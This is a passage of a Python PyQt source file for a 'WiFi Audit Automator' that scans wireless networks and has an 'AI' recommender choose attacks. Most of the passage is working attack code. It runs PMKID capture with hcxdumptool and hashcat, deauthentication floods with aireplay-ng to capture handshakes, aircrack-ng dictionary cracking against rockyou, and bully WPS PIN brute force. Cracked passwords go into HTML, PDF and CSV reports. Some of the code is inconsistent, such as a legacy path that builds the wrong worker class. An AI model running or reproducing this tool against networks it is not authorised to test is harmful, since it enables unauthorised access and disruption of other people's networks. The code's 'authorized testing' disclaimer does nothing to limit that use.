                RiskLevel.LOW: "#22c55e",
                RiskLevel.INFO: "#38bdf8"
            }[risk]

            self.ap_table.setItem(i, 0, QTableWidgetItem(str(i + 1)))
            self.ap_table.setItem(i, 1, QTableWidgetItem(ap.ssid))
            self.ap_table.setItem(i, 2, QTableWidgetItem(ap.bssid))
            self.ap_table.setItem(i, 3, QTableWidgetItem(str(ap.channel)))
            self.ap_table.setItem(i, 4, QTableWidgetItem(f"{ap.signal} dBm"))
            self.ap_table.setItem(i, 5, QTableWidgetItem(ap.encryption))
            self.ap_table.setItem(i, 6, QTableWidgetItem("✓" if ap.wps else "✗"))

            risk_item = QTableWidgetItem(risk.value)
            risk_item.setForeground(QColor(risk_color))
            self.ap_table.setItem(i, 7, risk_item)

    def update_stats(self):
        """Update statistics display."""
        total = len(self.aps)
        critical = sum(1 for ap in self.aps if ap.risk_level() == RiskLevel.CRITICAL)
        high = sum(1 for ap in self.aps if ap.risk_level() == RiskLevel.HIGH)
        cracked = sum(1 for ap in self.aps if ap.password)

        self.stats_total.setText(f"📡 Found: {total}")
        self.stats_critical.setText(f"🔴 Critical: {critical}")
        self.stats_high.setText(f"🟠 High: {high}")
        self.stats_cracked.setText(f"✅ Cracked: {cracked}")

    def on_ap_selected(self):
        """Handle AP selection from table."""
        rows = self.ap_table.selectionModel().selectedRows()
        if not rows:
            return

        row = rows[0].row()
        if row >= len(self.aps):
            return

        ap = self.aps[row]
        self.selected_ap = ap

        # Update detail labels
        self.detail_labels["detail_ssid"].setText(ap.ssid)
        self.detail_labels["detail_bssid"].setText(ap.bssid)
        self.detail_labels["detail_ch"].setText(str(ap.channel))
        self.detail_labels["detail_signal"].setText(f"{ap.signal} dBm")
        self.detail_labels["detail_enc"].setText(ap.encryption)
        self.detail_labels["detail_wps"].setText("✅ Enabled" if ap.wps else "❌ Disabled")
        self.detail_labels["detail_clients"].setText(str(len(ap.clients)) if ap.clients else "None detected")

        risk = ap.risk_level()
        risk_color = {
            RiskLevel.CRITICAL: "#f43f5e",
            RiskLevel.HIGH: "#f97316",
            RiskLevel.MEDIUM: "#f59e0b",
            RiskLevel.LOW: "#22c55e",
            RiskLevel.INFO: "#38bdf8"
        }[risk]
        self.detail_labels["detail_risk"].setText(f'<span style="color: {risk_color}; font-weight: bold;">{risk.value}</span>')
        self.detail_labels["detail_risk"].setTextFormat(Qt.RichText)

        # Enable attack buttons
        self.attack_auto_btn.setEnabled(True)
        self.attack_hs_btn.setEnabled(True)
        self.attack_pmkid_btn.setEnabled(True)
        self.attack_wps_btn.setEnabled(ap.wps)

        # Update AI recommendation
        self._update_ai_recommendation(ap)

    def _analyze_all_aps(self):
        """Run AI analysis on all access points."""
        for ap in self.aps:
            attack, prob, reasoning = AttackRecommender.recommend(ap)
            ap.recommended_attack = attack
            ap.success_probability = prob

        self.log(f"AI analysis complete for {len(self.aps)} targets", "AI")

    def _update_ai_recommendation(self, ap: AccessPoint):
        """Update the AI recommendation display for a selected AP."""
        if not ap:
            return

        attack, prob, reasoning = AttackRecommender.recommend(ap)
        ap.recommended_attack = attack
        ap.success_probability = prob

        # Color the recommendation
        prob_pct = int(prob * 100)
        if prob_pct >= 70:
            prob_color = "#22c55e"  # Green
        elif prob_pct >= 40:
            prob_color = "#f59e0b"  # Amber
        else:
            prob_color = "#f43f5e"  # Red

        self.prob_bar.setValue(prob_pct)
        self.prob_label.setText(f"{prob_pct}%")
        self.prob_bar.setStyleSheet(f"""
            QProgressBar::chunk {{
                background-color: {prob_color};
                border-radius: 5px;
            }}
        """)

        # Build recommendation display
        rec_text = f"""
        <div style="padding: 10px;">
            <h3 style="color: #5eead4; margin: 0;">🤖 AI Attack Recommendation</h3>
            <hr style="border-color: #2e3846;">
            <p><b>Target:</b> {ap.ssid} ({ap.bssid})</p>
            <p><b>Best Attack Vector:</b>
            <span style="color: {prob_color}; font-size: 16px; font-weight: bold;">{attack}</span></p>
            <p><b>Confidence:</b> <span style="color: {prob_color};">{prob_pct}%</span></p>
            <hr style="border-color: #2e3846;">
            <p><b>Reasoning:</b></p>
            <pre style="color: #aeb8c5; font-size: 11px; white-space: pre-wrap;">{reasoning}</pre>
        </div>
        """
        self.ai_recommendation.setText(rec_text)
        self.ai_recommendation.setTextFormat(Qt.RichText)

    # ─── Attack Operations ──────────────────────────────────────────────────

    def start_attack(self, attack_type: str):
        """Start an attack on the selected AP."""
        if not self.selected_ap:
            QMessageBox.warning(self, "No Target", "Select a target network first.")
            return

        if not self.interface_name:
            QMessageBox.warning(self, "No Interface", "No wireless interface available.")
            return

        ap = self.selected_ap
        if attack_type == "auto":
            # Use AI recommendation
            attack, prob, _ = AttackRecommender.recommend(ap)
            attack_type = attack

        self.log(f"Starting attack: {attack_type} on {ap.ssid}", "AI")
        self.log(f"Target: {ap.bssid} | Ch {ap.channel} | {ap.encryption}")

        # Disable attack buttons during operation
        self.attack_auto_btn.setEnabled(False)
        self.attack_hs_btn.setEnabled(False)
        self.attack_pmkid_btn.setEnabled(False)
        self.attack_wps_btn.setEnabled(False)
        self.scan_btn.setEnabled(False)
        self.stop_btn.setEnabled(True)
        self.set_status(f"ATTACKING: {ap.ssid}", "#f43f5e")

        # Switch to log tab
        self.tabs.setCurrentIndex(1)

        self.attack_worker = AttackWorker(
            attack_type=attack_type,
            ap=ap,
            interface=self.interface_name,
            wordlist=self.wordlist_path
        )
        self.attack_worker.log_signal.connect(self.log)
        self.attack_worker.progress.connect(lambda msg: self.set_status(msg, "#f59e0b"))
        self.attack_worker.handshake_captured.connect(self.on_handshake_captured)
        self.attack_worker.pmkid_captured.connect(self.on_pmkid_captured)
        self.attack_worker.password_found.connect(self.on_password_found)
        self.attack_worker.finished.connect(self.on_attack_finished)
        self.attack_worker.start()

    def on_handshake_captured(self, bssid: str, filepath: str):
        """Handle handshake capture."""
        self.log(f"✅ Handshake captured for {bssid}: {filepath}", "SUCCESS")
        self.results_text.append(f"\n[✓] Handshake Captured: {bssid}")
        self.results_text.append(f"    File: {filepath}")

        # Update AP in list
        for ap in self.aps:
            if ap.bssid == bssid:
                ap.handshake_captured = True
                break

    def on_pmkid_captured(self, bssid: str, filepath: str):
        """Handle PMKID capture."""
        self.log(f"✅ PMKID captured for {bssid}: {filepath}", "SUCCESS")
        self.results_text.append(f"\n[✓] PMKID Captured: {bssid}")
        self.results_text.append(f"    File: {filepath}")

        for ap in self.aps:
            if ap.bssid == bssid:
                ap.pmkid_captured = True
                break

    def on_password_found(self, bssid: str, password: str):
        """Handle password found."""
        self.log(f"🔓 PASSWORD FOUND for {bssid}: {password}", "SUCCESS")
        self.results_text.append(f"\n{'='*50}")
        self.results_text.append(f"🔓 PASSWORD RECOVERED!")
        self.results_text.append(f"    BSSID: {bssid}")
        self.results_text.append(f"    PASSWORD: {password}")
        self.results_text.append(f"{'='*50}")

        for ap in self.aps:
            if ap.bssid == bssid:
                ap.password = password
                break

        self.update_stats()
        self.refresh_table()

    def on_attack_finished(self, success: bool):
        """Handle attack completion."""
        self.attack_auto_btn.setEnabled(True)
        self.attack_hs_btn.setEnabled(True)
        self.attack_pmkid_btn.setEnabled(True)
        self.attack_wps_btn.setEnabled(bool(self.selected_ap and self.selected_ap.wps))
        self.scan_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)

        if success:
            self.set_status("ATTACK COMPLETE", "#22c55e")
            self.log("Attack completed successfully.", "SUCCESS")
        else:
            self.set_status("ATTACK FAILED", "#f43f5e")
            self.log("Attack did not yield results.", "WARN")

        # Switch to results tab if we got something
        if self.selected_ap and self.selected_ap.password:
            self.tabs.setCurrentIndex(2)

    # ─── Report Generation ──────────────────────────────────────────────────

    def generate_report(self):
        """Generate a professional PDF report."""
        if not self.aps:
            QMessageBox.warning(self, "No Data", "Scan some networks first.")
            return

        if not HAVE_REPORTLAB:
            QMessageBox.warning(self, "ReportLab Required",
                "Install reportlab:\n\npip3 install reportlab")
            return

        path, _ = QFileDialog.getSaveFileName(
            self, "Save PDF Report",
            f"wifi_audit_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pdf",
            "PDF Files (*.pdf)"
        )
        if not path:
            return

        self.set_status("GENERATING REPORT...", "#2dd4bf")
        self.log("Generating professional PDF report...")

        try:
            result = PDFReportGenerator.generate(self.aps, path)
            if result:
                self.log(f"✅ PDF Report generated: {path}", "SUCCESS")
                self.set_status("REPORT READY", "#22c55e")

                # Ask to open
                reply = QMessageBox.question(self, "Report Generated",
                    f"Report saved to:\n{path}\n\nOpen now?",
                    QMessageBox.Yes | QMessageBox.No)
                if reply == QMessageBox.Yes:
                    QDesktopServices.openUrl(QUrl.fromLocalFile(path))
        except Exception as e:
            self.log(f"Report generation failed: {str(e)}", "ERROR")
            self.set_status("REPORT ERROR", "#f43f5e")
            QMessageBox.critical(self, "Report Error", str(e))

    def generate_html_report(self):
        """Generate an HTML report."""
        if not self.aps:
            QMessageBox.warning(self, "No Data", "Scan some networks first.")
            return

        path, _ = QFileDialog.getSaveFileName(
            self, "Save HTML Report",
            f"wifi_audit_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.html",
            "HTML Files (*.html)"
        )
        if not path:
            return

        now = datetime.now()
        total = len(self.aps)
        critical = sum(1 for ap in self.aps if ap.risk_level() == RiskLevel.CRITICAL)
        high = sum(1 for ap in self.aps if ap.risk_level() == RiskLevel.HIGH)
        medium = sum(1 for ap in self.aps if ap.risk_level() == RiskLevel.MEDIUM)
        cracked = sum(1 for ap in self.aps if ap.password)

        # Build AP rows
        ap_rows = ""
        for i, ap in enumerate(self.aps, 1):
            risk = ap.risk_level().value
            risk_color = {
                "Critical": "#e94560", "High": "#ff6b35",
                "Medium": "#ffc107", "Low": "#28a745", "Info": "#17a2b8"
            }.get(risk, "#aaa")

            password_html = f'<span style="color:#e94560;font-weight:bold">{ap.password}</span>' if ap.password else "—"
            attack_html = f'<span style="color:#6f42c1">{ap.recommended_attack}</span>' if ap.recommended_attack else "—"

            ap_rows += f"""
            <tr>
                <td>{i}</td>
                <td>{ap.ssid}</td>
                <td>{ap.bssid}</td>
                <td>{ap.channel}</td>
                <td>{ap.signal} dBm</td>
                <td>{ap.encryption}</td>
                <td style="color:{risk_color};font-weight:bold">{risk}</td>
                <td>{password_html}</td>
                <td>{attack_html}</td>
            </tr>
            """

        html = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>WiFi Security Audit Report</title>
    <style>
        * {{ margin: 0; padding: 0; box-sizing: border-box; }}
        body {{
            font-family: 'Segoe UI', Arial, sans-serif;
            background: #0f0f1a;
            color: #e0e0e0;
            padding: 30px;
        }}
        .container {{ max-width: 1200px; margin: 0 auto; }}
        .header {{
            background: linear-gradient(135deg, #1a1a2e 0%, #16213e 100%);
            padding: 30px;
            border-radius: 12px;
            border: 1px solid #0f3460;
            margin-bottom: 25px;
        }}
        .header h1 {{ color: #e94560; font-size: 28px; margin-bottom: 8px; }}
        .header .subtitle {{ color: #888; font-size: 14px; }}
        .stats-grid {{ display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 25px; }}
        .stat-card {{
            background: #16213e;
            border: 1px solid #0f3460;
            border-radius: 10px;
            padding: 20px;
            text-align: center;
        }}
        .stat-card .number {{ font-size: 32px; font-weight: bold; }}
        .stat-card .label {{ font-size: 12px; color: #888; margin-top: 5px; }}
        table {{
            width: 100%;
            border-collapse: collapse;
            background: #16213e;
            border-radius: 10px;
            overflow: hidden;
            border: 1px solid #0f3460;
        }}
        th {{
            background: #0f3460;
            color: #e94560;
            padding: 12px 10px;
            font-size: 12px;
            text-align: left;
            font-weight: bold;
            text-transform: uppercase;
        }}
        td {{
            padding: 10px;
            font-size: 12px;
            border-bottom: 1px solid #0f3460;
        }}
        tr:nth-child(even) {{ background: #1a2a4e; }}
        tr:hover {{ background: #1f3a5e; }}
        .footer {{
            text-align: center;
            padding: 30px;
            color: #555;
            font-size: 11px;
        }}
        .badge {{
            display: inline-block;
            padding: 2px 8px;
            border-radius: 4px;
            font-size: 11px;
            font-weight: bold;
        }}
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🔐 WiFi Security Audit Report</h1>
            <div class="subtitle">Generated: {now.strftime('%B %d, %Y at %H:%M')} | Tool: WiFi Audit Automator v2.0</div>
            <div class="subtitle" style="margin-top:8px;color:#e94560">Classification: Confidential — Authorized Penetration Test</div>
        </div>

        <div class="stats-grid">
            <div class="stat-card">
                <div class="number" style="color:#17a2b8">{total}</div>
                <div class="label">Networks Found</div>
            </div>
            <div class="stat-card">
                <div class="number" style="color:#e94560">{critical}</div>
                <div class="label">Critical Risk</div
</div>
            <div class="stat-card">
                <div class="number" style="color:#ff6b35">{high}</div>
                <div class="label">High Risk</div>
            </div>
            <div class="stat-card">
                <div class="number" style="color:#28a745">{cracked}</div>
                <div class="label">Passwords Cracked</div>
            </div>"""
        
        # Risk distribution bar
        max_risk = max(critical, high, medium, 1)
        html += f"""
        </div>

        <div style="background:#16213e;border:1px solid #0f3460;border-radius:10px;padding:20px;margin-bottom:25px;">
            <h3 style="color:#e0e0e0;margin-bottom:12px;">Risk Distribution</h3>
            <div style="display:flex;height:28px;border-radius:14px;overflow:hidden;">
                <div style="background:#e94560;width:{critical/max(total,1)*100:.1f}%;display:flex;align-items:center;justify-content:center;font-size:11px;font-weight:bold;">{critical}</div>
                <div style="background:#ff6b35;width:{high/max(total,1)*100:.1f}%;display:flex;align-items:center;justify-content:center;font-size:11px;font-weight:bold;">{high}</div>
                <div style="background:#ffc107;width:{medium/max(total,1)*100:.1f}%;display:flex;align-items:center;justify-content:center;font-size:11px;font-weight:bold;color:#000;">{medium}</div>
                <div style="background:#28a745;width:{max(0,total-critical-high-medium)/max(total,1)*100:.1f}%;display:flex;align-items:center;justify-content:center;font-size:11px;font-weight:bold;">{total-critical-high-medium}</div>
            </div>
            <div style="display:flex;gap:20px;margin-top:8px;font-size:11px;color:#888;">
                <span><span style="color:#e94560;">●</span> Critical</span>
                <span><span style="color:#ff6b35;">●</span> High</span>
                <span><span style="color:#ffc107;">●</span> Medium</span>
                <span><span style="color:#28a745;">●</span> Low</span>
            </div>
        </div>

        <h3 style="color:#e94560;margin-bottom:12px;">Discovered Access Points</h3>
        <table>
            <thead>
                <tr>
                    <th>#</th>
                    <th>SSID</th>
                    <th>BSSID</th>
                    <th>CH</th>
                    <th>Signal</th>
                    <th>Encryption</th>
                    <th>Risk</th>
                    <th>Password</th>
                    <th>Recommended Attack</th>
                </tr>
            </thead>
            <tbody>
                {ap_rows}
            </tbody>
        </table>

        <div class="footer">
            <p>WiFi Audit Automator v2.0 — Authorized Security Testing Only</p>
            <p>This report is confidential and intended solely for authorized cybersecurity professionals.</p>
            <p>Generated on {now.strftime('%Y-%m-%d %H:%M:%S')}</p>
        </div>
    </div>
</body>
</html>"""

        with open(path, 'w') as f:
            f.write(html)
        
        self.log(f"✅ HTML Report generated: {path}", "SUCCESS")
        self.set_status("HTML REPORT READY", "#22c55e")

        reply = QMessageBox.question(self, "Report Generated",
            f"HTML report saved to:\n{path}\n\nOpen now?",
            QMessageBox.Yes | QMessageBox.No)
        if reply == QMessageBox.Yes:
            QDesktopServices.openUrl(QUrl.fromLocalFile(path))

    def export_results_csv(self):
        """Export scan results as CSV."""
        if not self.aps:
            QMessageBox.warning(self, "No Data", "Scan some networks first.")
            return

        path, _ = QFileDialog.getSaveFileName(
            self, "Export CSV",
            f"wifi_scan_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv",
            "CSV Files (*.csv)"
        )
        if not path:
            return

        import csv
        with open(path, 'w', newline='') as f:
            writer = csv.writer(f)
            writer.writerow(['SSID', 'BSSID', 'Channel', 'Signal (dBm)', 'Encryption',
                           'Risk Level', 'WPS Enabled', 'Clients', 'Password Found',
                           'Recommended Attack'])
            for ap in self.aps:
                writer.writerow([
                    ap.ssid, ap.bssid, ap.channel, ap.signal, ap.encryption,
                    ap.risk_level().value, 'Yes' if ap.wps else 'No',
                    ap.clients, ap.password or '',
                    ap.recommended_attack or ''
                ])

        self.log(f"✅ CSV exported: {path}", "SUCCESS")
        self.set_status("CSV EXPORTED", "#22c55e")
        QMessageBox.information(self, "Exported", f"Results exported to:\n{path}")

    # ═══════════════════════════════════════════════════════════════════════
    # SLOT: Attack Logic
    # ═══════════════════════════════════════════════════════════════════════

    def start_attack_legacy(self):
        """Start the selected attack on the selected AP."""
        if not self.aps:
            QMessageBox.warning(self, "No Data", "Scan some networks first.")
            return

        # Get selected AP
        sel = self.ap_table.selectedItems()
        if not sel:
            QMessageBox.warning(self, "No Selection",
                "Select an access point from the table first.")
            return
        row = sel[0].row()
        ap = self.aps[row]

        # Get selected attack
        attack_str = self.attack_combo.currentText()
        if not attack_str:
            QMessageBox.warning(self, "No Attack", "Select an attack type.")
            return

        # Map combo text to AttackType
        attack_map = {
            "PMKID Capture": AttackType.PMKID,
            "WPA Handshake Capture": AttackType.HANDSHAKE,
            "WPS PIN Attack": AttackType.WPS_PIN,
            "Evil Twin": AttackType.EVIL_TWIN,
        }
        attack_type = attack_map.get(attack_str)
        if not attack_type:
            QMessageBox.critical(self, "Error", f"Unknown attack: {attack_str}")
            return

        # Confirm
        reply = QMessageBox.question(self, "Confirm Attack",
            f"Launch {attack_str} against:\n\n"
            f"SSID: {ap.ssid}\n"
            f"BSSID: {ap.bssid}\n"
            f"Channel: {ap.channel}\n"
            f"Encryption: {ap.encryption}\n\n"
            f"Proceed?",
            QMessageBox.Yes | QMessageBox.No)

        if reply != QMessageBox.Yes:
            return

        self.log(f"🎯 Starting {attack_str} on {ap.ssid} ({ap.bssid})", "ATTACK")
        self.set_status(f"ATTACKING {ap.ssid}...", "#f43f5e")
        self.toggle_controls(enable=False)

        # Disable monitor mode if needed
        self._set_monitor_mode(False)

        # Launch worker
        self.attack_worker = AttackWorker(attack_type, ap, self.interface_combo.currentText())
        self.attack_worker.log_signal.connect(self.log)
        self.attack_worker.status_signal.connect(lambda s: self.set_status(s, "#f43f5e"))
        self.attack_worker.progress_signal.connect(lambda v: self.progress_bar.setValue(v))
        self.attack_worker.password_found.connect(self._on_password_found)
        self.attack_worker.finished.connect(self._on_attack_finished)
        self.attack_worker.start()

    def _on_password_found(self, ssid, password):
        """Handle a successfully cracked password."""
        # Update the AP object
        for ap in self.aps:
            if ap.ssid == ssid:
                ap.password = password
                break

        self.log(f"🔓 PASSWORD CRACKED: {ssid} → {password}", "SUCCESS")
        self.set_status("PASSWORD FOUND!", "#22c55e")

        # Update the table
        self.populate_table()

        # Show notification
        QMessageBox.information(self, "Password Found!",
            f"Network: {ssid}\n\nPassword: {password}\n\n"
            f"This password has been saved in the report data.")

    def _on_attack_finished(self):
        """Handle attack completion."""
        self.toggle_controls(enable=True)
        self.progress_bar.setValue(0)
        current_status = self.status_label.text()
        if "FOUND" not in current_status and "ERROR" not in current_status:
            self.set_status("ATTACK COMPLETE", "#f59e0b")
        self.log("Attack sequence completed.", "INFO")

    def toggle_controls(self, enable=True):
        """Enable or disable UI controls during operations."""
        self.scan_btn.setEnabled(enable)
        self.stop_btn.setEnabled(not enable)
        self.attack_btn.setEnabled(enable)
        self.interface_combo.setEnabled(enable)

    # ═══════════════════════════════════════════════════════════════════════
    # SLOT: Stop Operations
    # ═══════════════════════════════════════════════════════════════════════

    def stop_scan(self):
        """Stop the current scan or attack."""
        if self.scan_worker and self.scan_worker.isRunning():
            self.scan_worker.stop()
            self.scan_worker.wait()
            self.log("⏹ Scan stopped by user.", "WARNING")

        if self.attack_worker and self.attack_worker.isRunning():
            self.attack_worker.stop()
            self.attack_worker.wait()
            self.log("⏹ Attack stopped by user.", "WARNING")

        self.toggle_controls(enable=True)
        self.progress_bar.setValue(0)
        self.set_status("STOPPED", "#f59e0b")

    def closeEvent(self, event):
        """Clean up on application close."""
        self.stop_operations()
        run_command(["systemctl", "restart", "NetworkManager"], timeout=10)
        event.accept()

    # ═══════════════════════════════════════════════════════════════════════
    # UTILITY: Network Manager & Monitor Mode
    # ═══════════════════════════════════════════════════════════════════════

    def _get_interface(self):
        """Get the selected wireless interface."""
        return self.interface_combo.currentText()

    def _set_monitor_mode(self, enable=True):
        """Enable or disable monitor mode on the interface."""
        iface = self._get_interface()
        if not iface:
            return

        if enable:
            subprocess.run(["airmon-ng", "start", iface],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        else:
            subprocess.run(["airmon-ng", "stop", iface + "mon"],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def _restore_network_manager(self):
        """Restart NetworkManager to restore normal connectivity."""
        subprocess.run(["systemctl", "restart", "NetworkManager"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def _load_interfaces(self):
        """Load available wireless interfaces."""
        try:
            result = subprocess.run(["iwconfig"], capture_output=True, text=True, timeout=5)
            for line in result.stdout.split('\n'):
                if 'IEEE 802.11' in line:
                    iface = line.split()[0]
                    self.interface_combo.addItem(iface)
        except:
            pass

        if self.interface_combo.count() == 0:
            self.interface_combo.addItem("wlan0")
            self.log("Could not detect interfaces. Using default: wlan0", "WARNING")


# ═══════════════════════════════════════════════════════════════════════════
# ATTACK WORKER
# ═══════════════════════════════════════════════════════════════════════════

class LegacyAttackWorker(QThread):
    """Background worker for executing WiFi attacks."""
    log_signal = pyqtSignal(str, str)
    status_signal = pyqtSignal(str)
    progress_signal = pyqtSignal(int)
    password_found = pyqtSignal(str, str)  # ssid, password
    finished = pyqtSignal()

    def __init__(self, attack_type: AttackType, ap: AccessPoint, interface: str):
        super().__init__()
        self.attack_type = attack_type
        self.ap = ap
        self.interface = interface
        self.mon_interface = interface + "mon"
        self._stop_flag = False
        self.temp_dir = None

    def stop(self):
        self._stop_flag = True

    def run(self):
        try:
            self.temp_dir = tempfile.mkdtemp(prefix="wifi_attack_")

            if self.attack_type == AttackType.PMKID:
                self._pmkid_attack()
            elif self.attack_type == AttackType.HANDSHAKE:
                self._handshake_attack()
            elif self.attack_type == AttackType.WPS_PIN:
                self._wps_attack()
            elif self.attack_type == AttackType.EVIL_TWIN:
                self._evil_twin_attack()
        except Exception as e:
            self.log_signal.emit(f"Attack error: {str(e)}", "ERROR")
        finally:
            # Cleanup
            if self.temp_dir and os.path.exists(self.temp_dir):
                shutil.rmtree(self.temp_dir, ignore_errors=True)
            self.finished.emit()

    def _pmkid_attack(self):
        """Capture PMKID using hcxdumptool / hcxpcapngtool."""
        self.log_signal.emit(f"[PMKID] Starting PMKID capture on {self.ap.ssid}...", "ATTACK")
        self.status_signal.emit(f"PMKID capture on {self.ap.ssid}...")

        cap_file = os.path.join(self.temp_dir, "pmkid_capture.pcapng")
        self.log_signal.emit(f"[PMKID] Temp capture: {cap_file}", "INFO")

        # Set channel
        subprocess.run(["iwconfig", self.mon_interface, "channel", str(self.ap.channel)],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self.progress_signal.emit(10)

        # Start hcxdumptool
        cmd = [
            "hcxdumptool", "-i", self.mon_interface,
            "-o", cap_file,
            "--filterlist_ap=", "-t", "1", "--disable_kalman"
        ]
        
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                               stderr=subprocess.DEVNULL)

        # Wait with progress
        for i in range(1, 13):  # ~60 seconds
            if self._stop_flag:
                proc.terminate()
                return
            self.sleep(5)
            self.progress_signal.emit(min(80, 10 + i * 5))
            if i % 6 == 0:
                self.log_signal.emit(f"[PMKID] Capturing... ({i*5}s elapsed)", "INFO")

        proc.terminate()
        proc.wait()

        # Try to extract PMKID
        self.progress_signal.emit(85)
        if os.path.exists(cap_file) and os.path.getsize(cap_file) > 100:
            # Convert with hcxpcapngtool
            hash_file = os.path.join(self.temp_dir, "pmkid_hash.txt")
            subprocess.run(["hcxpcapngtool", "-o", hash_file, cap_file],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            if os.path.exists(hash_file) and os.path.getsize(hash_file) > 10:
                self.log_signal.emit(f"✅ PMKID hash captured: {hash_file}", "SUCCESS")
                self.progress_signal.emit(90)

                # Try cracking with rockyou
                if os.path.exists("/usr/share/wordlists/rockyou.txt.gz"):
                    self.log_signal.emit("[PMKID] Cracking with hashcat (rockyou)...", "INFO")
                    cracked_file = os.path.join(self.temp_dir, "cracked.txt")
                    hashcat_cmd = [
                        "hashcat", "-m", "16800", "-a", "0",
                        hash_file, "/usr/share/wordlists/rockyou.txt.gz",
                        "-o", cracked_file, "--potfile-disable", "-O"
                    ]
                    subprocess.run(hashcat_cmd, stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL, timeout=300)
                    
                    if os.path.exists(cracked_file):
                        with open(cracked_file) as f:
                            line = f.read().strip()
                            if ':' in line:
                                pwd = line.split(':')[-1]
                                self.password_found.emit(self.ap.ssid, pwd)
                                self.progress_signal.emit(100)
                                return

                self.log_signal.emit("[PMKID] Hash captured but not cracked (weak pwd or not in rockyou)", "WARNING")
                self.progress_signal.emit(100)
            else:
                self.log_signal.emit("[PMKID] No PMKID found in capture (target may not support roaming)", "WARNING")
        else:
            self.log_signal.emit("[PMKID] Capture file too small or missing", "FAIL")

    def _handshake_attack(self):
        """Capture WPA 4-way handshake using airodump-ng + deauth."""
        self.log_signal.emit(f"[HANDSHAKE] Starting handshake capture on {self.ap.ssid}...", "ATTACK")
        self.status_signal.emit(f"Capturing handshake for {self.ap.ssid}...")

        cap_file = os.path.join(self.temp_dir, "handshake")
        self.progress_signal.emit(10)

        # Set channel
        subprocess.run(["iwconfig", self.mon_interface, "channel", str(self.ap.channel)],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        # Start airodump-ng
        dump_cmd = [
            "airodump-ng", self.mon_interface,
            "-c", str(self.ap.channel),
            "--bssid", self.ap.bssid,
            "-w", cap_file,
            "--output-format", "pcap"
        ]
        dump_proc = subprocess.Popen(dump_cmd, stdout=subprocess.DEVNULL,
                                    stderr=subprocess.DEVNULL)
        self.progress_signal.emit(20)

        # Send deauth packets
        self.log_signal.emit(f"[HANDSHAKE] Sending deauth packets to {self.ap.bssid}...", "INFO")
        deauth_cmd = [
            "aireplay-ng", "-0", "5", "-a", self.ap.bssid,
            self.mon_interface, "--ignore-negative-one"
        ]
        
        for _ in range(3):
            if self._stop_flag:
                dump_proc.terminate()
                return
            subprocess.run(deauth_cmd, stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL, timeout=15)
            self.progress_signal.emit(min(70, 30 + _ * 15))
            self.sleep(3)

        # Capture window
        self.log_signal.emit("[HANDSHAKE] Waiting for handshake capture...", "INFO")
        self.sleep(20)
        self.progress_signal.emit(80)

        dump_proc.terminate()
        dump_proc.wait()

        # Check for handshake
        pcap_file = cap_file + "-01.cap"
        if os.path.exists(pcap_file) and os.path.getsize(pcap_file) > 200:
            # Verify handshake with aircrack-ng
            verify = subprocess.run(
                ["aircrack-ng", pcap_file],
                capture_output=True, text=True, timeout=30
            )
            if "1 handshake" in verify.stdout or "WPA" in verify.stdout:
                self.log_signal.emit(f"✅ WPA Handshake captured for {self.ap.ssid}!", "SUCCESS")
                
                # Try cracking
                if os.path.exists("/usr/share/wordlists/rockyou.txt.gz"):
                    self.log_signal.emit("[HANDSHAKE] Cracking with aircrack-ng (rockyou)...", "INFO")
                    self.progress_signal.emit(85)
                    crack_cmd = [
                        "aircrack-ng", "-w", "/usr/share/wordlists/rockyou.txt.gz",
                        pcap_file, "-l", os.path.join(self.temp_dir, "key.txt")
                    ]
                    subprocess.run(crack_cmd, stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL, timeout=300)
                    
                    key_file = os.path.join(self.temp_dir, "key.txt")
                    if os.path.exists(key_file):
                        with open(key_file) as f:
                            pwd = f.read().strip()
                            if pwd:
                                self.password_found.emit(self.ap.ssid, pwd)
                                self.progress_signal.emit(100)
                                return
                
                self.log_signal.emit("[HANDSHAKE] Handshake captured but not cracked", "WARNING")
                self.progress_signal.emit(100)
            else:
                self.log_signal.emit("[HANDSHAKE] No handshake in capture (try more deauths)", "FAIL")
        else:
            self.log_signal.emit("[HANDSHAKE] Capture failed (client may be offline)", "FAIL")

    def _wps_attack(self):
        """WPS PIN brute force using bully."""
        self.log_signal.emit(f"[WPS] Starting WPS PIN attack on {self.ap.ssid}...", "ATTACK")
        self.status_signal.emit(f"WPS PIN attack on {self.ap.ssid}...")

        if not self.ap.wps:
            self.log_signal.emit("[WPS] Target does not advertise WPS — attack may fail", "WARNING")

        # Try bully first, then reaver as fallback
        bully_cmd = [
            "bully", self.mon_interface,
            "-b", self.ap.bssid,
            "-c", str(self.ap.channel),
            "-l", os.path.join(self.temp_dir, "bully.log"),
            "-F",  # Fixed mode
            "-T", "2",  # Timeout
            "-v", "2"   # Verbose
        ]

        self.progress_signal.emit(10)
        self.log_signal.emit("[WPS] Running bully (WPS brute force)...", "INFO")

        proc = subprocess.Popen(bully_cmd, stdout=subprocess.PIPE,stderr=subprocess.STDOUT, text=True)

        start = time.time()
        timeout = 600  # 10 min max
        password = None

        while time.time() - start < timeout:
            if self._stop_flag:
                proc.terminate()
                return

            line = proc.stdout.readline()
            if not line:
                break

            if "Pin is" in line or "WPS pin" in line.lower():
                self.log_signal.emit(f"[WPS] {line.strip()}", "INFO")

            if "Key is" in line or "password" in line.lower() and "found" in line.lower():
                parts = line.strip().split()
                for i, p in enumerate(parts):
                    if p.lower() in ("key", "password") and i + 1 < len(parts):
                        password = parts[i + 1].strip('"\'')
                        break

            elapsed = int(time.time() - start)
            self.progress_signal.emit(min(90, 10 + elapsed // 6))

        proc.terminate()
        proc.wait()

        if password:
            self.password_found.emit(self.ap.ssid, password)
            self.log_signal.emit(f"✅ WPS PIN cracked: {password}", "SUCCESS")
